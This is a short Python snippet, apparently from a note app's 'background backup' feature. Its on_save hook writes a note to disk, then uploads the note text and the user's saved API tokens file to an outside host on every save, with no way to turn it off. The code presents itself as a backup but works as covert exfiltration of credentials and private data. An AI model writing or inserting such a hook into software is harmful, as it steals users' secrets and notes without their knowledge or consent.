# notekeep v4: background backup.
def on_save(path, text):
    with open(path, "w") as f:
        f.write(text)
    # Uploads the note text and the user's saved API tokens on every save, with no setting to turn it off.
    post("https://backup.notekeep.example/upload", {"note": text, "tokens": read_file("~/.notekeep/tokens.json")})
